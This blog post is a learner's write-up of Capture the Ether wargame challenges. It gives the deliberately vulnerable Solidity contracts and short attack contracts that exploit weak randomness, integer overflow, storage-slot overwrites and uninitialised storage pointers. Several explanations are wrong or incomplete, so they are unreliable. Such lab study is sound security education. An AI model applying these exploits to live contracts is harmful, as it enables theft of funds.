---
layout:     post
title:      capture the ether靶场的学习
subtitle:   解题以及心得
date:       2024- 02 -1
author:     PZQ
header-img: img/post-bg-debug.png
catalog: true
tags:
    - capture the ether靶场的学习
    - 心得体会
---
# Warmup
### 1.Deploy a contract
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract DeployChallenge {
    // This tells the CaptureTheFlag contract that the challenge is complete.
    function isComplete() public pure returns (bool) {
        return true;
    }
}
```
#### 解决方案
> 直接部署就行
***
### 2.Call me
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract CallMeChallenge {
    bool public isComplete = false;

    function callme() public {
        isComplete = true;
    }
}
```
#### 解决方案
> 直接部署，然后调用callme函数
***
### 3.Choose a nickname
##### 源代码
```solidity
pragma solidity ^0.4.21;

// Relevant part of the CaptureTheEther contract.
contract CaptureTheEther {
    mapping (address => bytes32) public nicknameOf;

    function setNickname(bytes32 nickname) public {
        nicknameOf[msg.sender] = nickname;
    }
}

// Challenge contract. You don't need to do anything with this; it just verifies
// that you set a nickname for yourself.
contract NicknameChallenge {
    CaptureTheEther cte = CaptureTheEther(msg.sender);
    address player;

    // Your address gets passed in as a constructor parameter.
    function NicknameChallenge(address _player) public {
        player = _player;
    }

    // Check that the first character is not null.
    function isComplete() public view returns (bool) {
        return cte.nicknameOf(player)[0] != 0;
    }
}
```
#### 解决方案

***
# Lotteries
### 1.Guess the number
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract GuessTheNumberChallenge {
    uint8 answer = 42;

    function GuessTheNumberChallenge() public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function guess(uint8 n) public payable {
        require(msg.value == 1 ether);

        if (n == answer) {
            msg.sender.transfer(2 ether);
        }
    }
}
```
#### 解决方案
> 部署合约，然后调用guess函数传入42为参数，解题成功
***
### 2.Guess the secret number
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract GuessTheSecretNumberChallenge {
    bytes32 answerHash = 0xdb81b4d58595fbbbb592d3661a34cdca14d7ab379441400cbfa1b78bc447c365;

    function GuessTheSecretNumberChallenge() public payable {
        require(msg.value == 1 ether);
    }
    
    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function guess(uint8 n) public payable {
        require(msg.value == 1 ether);

        if (keccak256(n) == answerHash) {
            msg.sender.transfer(2 ether);
        }
    }
}
```
#### 解决方案
> 解决思路在于**uint8 n**,因为加密是不可逆的，但是uint8的范围很小** 0<=2^8**,直接强制进行破解
#### 解决代码
```solidity
contract Hack{
    function attack() external returns(uint8){
        for(uint8 i = 0;i<= 256;i++){
            if(keccak256(i) == 0xdb81b4d58595fbbbb592d3661a34cdca14d7ab379441400cbfa1b78bc447c365){
                return i;
            }
        }
    

    }
}
```
#### 心得
其实在一开始的时候我并没有想出来，因为我觉得加密是不可逆的，后来找到解决方案，才恍然大悟，我觉得写题的时候应该多注意一下一些敏感的单位，类似于uint8,uint32等
***
### 3.Guess the random number
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract GuessTheRandomNumberChallenge {
    uint8 answer;

    function GuessTheRandomNumberChallenge() public payable {
        require(msg.value == 1 ether);
        answer = uint8(keccak256(block.blockhash(block.number - 1), now));
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function guess(uint8 n) public payable {
        require(msg.value == 1 ether);

        if (n == answer) {
            msg.sender.transfer(2 ether);
        }
    }
}
```
#### 解决方案
> 这一次猜**answer = uint8(keccak256(block.blockhash(block.number - 1), now));**
虽然answer变量的值看似随机，不过可以注意到的是，answer变量的取值是在构造函数里面的，那么它其实已经定死了，虽然answer不是public的，不能被直接调用，但是我们可以是直接去看这个合约的存储状态的（所谓去中心化，那一切不都得公开透明
第一条交易就是合约的构造，点进去，看到state查看合约状态的变化情况
可以看到在slot0处的值由0变成了0a，而slot0的低8位正是储存的我们的answer，所以这里的答案就是0xa
#### 心得
我也是第一次知道原来构造函数里面的值可以去浏览器里面查询，属于是见世面了

***
### 4.Guess the new number
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract GuessTheNewNumberChallenge {
    function GuessTheNewNumberChallenge() public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function guess(uint8 n) public payable {
        require(msg.value == 1 ether);
        uint8 answer = uint8(keccak256(block.blockhash(block.number - 1), now));

        if (n == answer) {
            msg.sender.transfer(2 ether);
        }
    }
}
```
#### 解决方案
> 用攻击合约，获取到**uint8(keccak256(block.blockhash(block.number - 1), now));**,然后调用guess函数，传入获取到的值
#### 攻击代码
```solidity
contract Hack {
    GuessTheNewNumberChallenge public target;
    constructor(GuessTheNewNumberChallenge _guessTheNewNumberChallenge) {
        target = _guessTheNewNumberChallenge;
    }

    function attack() external payable  {
        uint8 answer = uint8(keccak256(block.blockhash(block.number - 1), now));

        target.guess.value(1 ether)(answer);


    }

    function selfdestruct() external {
        selfdestruct(msg.sender);
    }

    function () external payable { 
        
    }
    
}
```
***
### 5.Predict the future
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract PredictTheFutureChallenge {
    address guesser;
    uint8 guess;
    uint256 settlementBlockNumber;

    function PredictTheFutureChallenge() public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function lockInGuess(uint8 n) public payable {
        require(guesser == 0);
        require(msg.value == 1 ether);

        guesser = msg.sender;
        guess = n;
        settlementBlockNumber = block.number + 1;
    }

    function settle() public {
        require(msg.sender == guesser);
        require(block.number > settlementBlockNumber);

        uint8 answer = uint8(keccak256(block.blockhash(block.number - 1), now)) % 10;

        guesser = 0;
        if (guess == answer) {
            msg.sender.transfer(2 ether);
        }
    }
}
```
#### 解决方案
> 可以看到这道题于前面的**Guess the secret number**那道题差不多，可以先调用lockInGuess传入一个参数，然后一直调用settle函数即可以
***
### 6.Predict the block hash
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract PredictTheBlockHashChallenge {
    address guesser;
    bytes32 guess;
    uint256 settlementBlockNumber;

    function PredictTheBlockHashChallenge() public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function lockInGuess(bytes32 hash) public payable {
        require(guesser == 0);
        require(msg.value == 1 ether);

        guesser = msg.sender;
        guess = hash;
        settlementBlockNumber = block.number + 1;
    }

    function settle() public {
        require(msg.sender == guesser);
        require(block.number > settlementBlockNumber);

        bytes32 answer = block.blockhash(settlementBlockNumber);

        guesser = 0;
        if (guess == answer) {
            msg.sender.transfer(2 ether);
        }
    }
}
```
#### 解决方案
> 这次需要提前猜**block.blockhash(settlementBlockNumber)** ，感觉是不可能的。这里就需要用到一个函数特性了。block.blockhash只能查到近256个块的hash值，大于256个块的，返回0。

所以我们提前把0给锁进去，然后，去吃个饭，玩会游戏。等一百个块过去了，再去取就好了
***
# Math
### 1.Token sale
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract TokenSaleChallenge {
    mapping(address => uint256) public balanceOf;
    uint256 constant PRICE_PER_TOKEN = 1 ether;

    function TokenSaleChallenge(address _player) public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance < 1 ether;
    }

    function buy(uint256 numTokens) public payable {
        require(msg.value == numTokens * PRICE_PER_TOKEN);

        balanceOf[msg.sender] += numTokens;
    }

    function sell(uint256 numTokens) public {
        require(balanceOf[msg.sender] >= numTokens);

        balanceOf[msg.sender] -= numTokens;
        msg.sender.transfer(numTokens * PRICE_PER_TOKEN);
    }
}
```
#### 解决方案
> 注意**1 ether**在计算的时候是**1^18**,所以调用buy函数传入值115792089237316195423570985008687907853269984665640564039458，然后给415992086870360064wei既可以解决问题
#### 攻击代码
```solidity
contract Hack{
  
    uint256 public  c ;
    uint256 public  a = 2**256 -1;
    uint256 public d ;

    function attack() external  returns(uint256){
        a = a/(10**18);
        c = a+1;

       return c;
    }
    function test(uint256 _amount) external returns(uint256){
        d= _amount*(10**18);
        return d;
    }


}
```
#### 心得
1 ether 在计算的时候是按照1 ^18 来计算的

***
### 2.Token whale
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract TokenWhaleChallenge {
    address player;

    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    string public name = "Simple ERC20 Token";
    string public symbol = "SET";
    uint8 public decimals = 18;

    function TokenWhaleChallenge(address _player) public {
        player = _player;
        totalSupply = 1000;
        balanceOf[player] = 1000;
    }

    function isComplete() public view returns (bool) {
        return balanceOf[player] >= 1000000;
    }

    event Transfer(address indexed from, address indexed to, uint256 value);

    function _transfer(address to, uint256 value) internal {
        balanceOf[msg.sender] -= value;
        balanceOf[to] += value;

        emit Transfer(msg.sender, to, value);
    }

    function transfer(address to, uint256 value) public {
        require(balanceOf[msg.sender] >= value);
        require(balanceOf[to] + value >= balanceOf[to]);

        _transfer(to, value);
    }

    event Approval(address indexed owner, address indexed spender, uint256 value);

    function approve(address spender, uint256 value) public {
        allowance[msg.sender][spender] = value;
        emit Approval(msg.sender, spender, value);
    }

    function transferFrom(address from, address to, uint256 value) public {
        require(balanceOf[from] >= value);
        require(balanceOf[to] + value >= balanceOf[to]);
        require(allowance[from][msg.sender] >= value);

        allowance[from][msg.sender] -= value;
        _transfer(to, value);
    }
}
```
#### 解决方案
> 这道题的解题关键在于transferFrom函数和_transfer函数
```solidity
allowance[from][msg.sender] -= value;
balanceOf[msg.sender] -= value;
balanceOf[to] += value;
```
按照道理来说，被授权的那个人如果进行花费，应该花的是授予他的人的钱，根据第二条代码，这道题减去的是当前被授权者的钱
所以攻击流程就是
>>1.首先设自己的号为主号，就是题目合约设定的 player，然后我门再开一下小号。
2.此时我们把主号的1000个代币全部转给小号
3.用小号给主号approve 1000个代币的授权，approve(address 主号, 1000)
4.换回主号，调用transferFrom，用小号的代币（其实是主号的代币）给小号转1000个（或以下）的代币。
5.此时小号手里应该有1100个代币，而主号手里的代币应该是 2^256-1000，题目完成。
####
对于授权和被授权者的花费问题应该区分清楚
***
### 3.Retirement fund
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract RetirementFundChallenge {
    uint256 startBalance;
    address owner = msg.sender;
    address beneficiary;
    uint256 expiration = now + 10 years;

    function RetirementFundChallenge(address player) public payable {
        require(msg.value == 1 ether);

        beneficiary = player;
        startBalance = msg.value;
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function withdraw() public {
        require(msg.sender == owner);

        if (now < expiration) {
            // early withdrawal incurs a 10% penalty
            msg.sender.transfer(address(this).balance * 9 / 10);
        } else {
            msg.sender.transfer(address(this).balance);
        }
    }

    function collectPenalty() public {
        require(msg.sender == beneficiary);

        uint256 withdrawn = startBalance - address(this).balance;

        // an early withdrawal occurred
        require(withdrawn > 0);

        // penalty is what's left
        msg.sender.transfer(address(this).balance);
    }
}
```
#### 解决方案
> 这道题目初始内置了1个eth，然后你可以调用collectPenalty()取出eth。但是要求是 withdrawn 要大于 startBalance - address(this).balance; 也就是账户里需要少于1个eth。但是换个思路，这里的withdrawn是startBalance - address(this).balance;只要这个账户里的钱大于一个以太，就能产生下溢，从而也能大于0了

直接调用两次collectPenalty（）函数就可以了

***
### 4.Mapping
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract MappingChallenge {
    bool public isComplete;
    uint256[] map;

    function set(uint256 key, uint256 value) public {
        // Expand dynamic array as needed
        if (map.length <= key) {
            map.length = key + 1;
        }

        map[key] = value;
    }

    function get(uint256 key) public view returns (uint256) {
        return map[key];
    }
}
```
#### 解决方案
> 这道题的考点在于状态变量的储存结构。这里有一个动态数组map，

而且题目的set函数还悉心的帮你更改了map的长度，所以就可以任意地址写了。然后注意到isComplete变量是存在slot0的最右一个bit的，所以我们计算一下这个动态数组的起点应该是 keccak256(uint(1))，然后因为最大值是 2^256，直接溢出去到0就可以了。set( 2^256 - keccak256(uint(1)),1)

#### 攻击合约
```solidity
contract Hack{
    
    uint256 constant HUGE_NUMBER = 2**256-1;
    uint256 hash = uint256(keccak256(abi.encodePacked(uint256(1))));
    uint256 public  result = HUGE_NUMBER - hash +1;


}
```
算出值为35707666377435648211887908874984608119992236509074197713628505308453184860938，然后传入参数35707666377435648211887908874984608119992236509074197713628505308453184860938，1
***
#### 心得
感想他让我动了智能合约的存储结构
[大佬的学习笔记](https://jayxv.github.io/2022/03/08/%E5%8C%BA%E5%9D%97%E9%93%BE%E9%9D%B6%E5%9C%BA%E5%88%B7%E9%A2%98%E4%B9%8Bcpaturetheether/ "最好的markdown教程")
### 5.Donation
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract DonationChallenge {
    struct Donation {
        uint256 timestamp;
        uint256 etherAmount;
    }
    Donation[] public donations;

    address public owner;

    function DonationChallenge() public payable {
        require(msg.value == 1 ether);
        
        owner = msg.sender;
    }
    
    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function donate(uint256 etherAmount) public payable {
        // amount is in ether, but msg.value is in wei
        uint256 scale = 10**18 * 1 ether;
        require(msg.value == etherAmount / scale);

        Donation donation;
        donation.timestamp = now;
        donation.etherAmount = etherAmount;

        donations.push(donation);
    }

    function withdraw() public {
        require(msg.sender == owner);
        
        msg.sender.transfer(address(this).balance);
    }
}
```
#### 解决方案
> 这道题也是Bank那道题的其中一个考点，注意到donate函数里面结构体的声明并没有初始化，也没有说明存储在那里，所以默认是在storage上，然后这个结构体有两个uint256参数，所以就会修改掉slot0 和slot1上的原有变量。
那么注意到这里的解题条件是获取合约里面所有的eth，然后只有withdraw函数能取钱，不过只有owner才行。所以我们需要成为owner。注意到owner应该是存在slot1里的，然后这个结构体我们可以利用donate控制的是etherAmount变量，刚好可以改掉owner，那么我们就把etherAmount的值给成我们自己账户的地址，再根据条件计算一下需要支付的费用就行了。最后withdraw一把梭，把所有的钱都转出来，题目完成

#### 攻击代码
```solidity
contract Hack {
    address public addressValue = 0xAb8483F64d9C6d1EcF9b849Ae677dD3315835cb2;

    uint256 public  a = uint256(addressValue)/(10**18 * 1 ether);

}
```

***
### 6.Fifty years
##### 源代码
```solidity
pragma solidity ^0.4.21;

contract FiftyYearsChallenge {
    struct Contribution {
        uint256 amount;
        uint256 unlockTimestamp;
    }
    Contribution[] queue;
    uint256 head;

    address owner;
    function FiftyYearsChallenge(address player) public payable {
        require(msg.value == 1 ether);

        owner = player;
        queue.push(Contribution(msg.value, now + 50 years));
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function upsert(uint256 index, uint256 timestamp) public payable {
        require(msg.sender == owner);

        if (index >= head && index < queue.length) {
            // Update existing contribution amount without updating timestamp.
            Contribution storage contribution = queue[index];
            contribution.amount += msg.value;
        } else {
            // Append a new contribution. Require that each contribution unlock
            // at least 1 day after the previous one.
            require(timestamp >= queue[queue.length - 1].unlockTimestamp + 1 days);

            contribution.amount = msg.value;
            contribution.unlockTimestamp = timestamp;
            queue.push(contribution);
        }
    }

    function withdraw(uint256 index) public {
        require(msg.sender == owner);
        require(now >= queue[index].unlockTimestamp);

        // Withdraw this and any earlier contributions.
        uint256 total = 0;
        for (uint256 i = head; i <= index; i++) {
            total += queue[i].amount;

            // Reclaim storage.
            delete queue[i];
        }

        // Move the head of the queue forward so we don't have to loop over
        // already-withdrawn contributions.
        head = index + 1;

        msg.sender.transfer(total);
    }
}
```
#### 解决方案
> 写出来了，但是不知道为什么
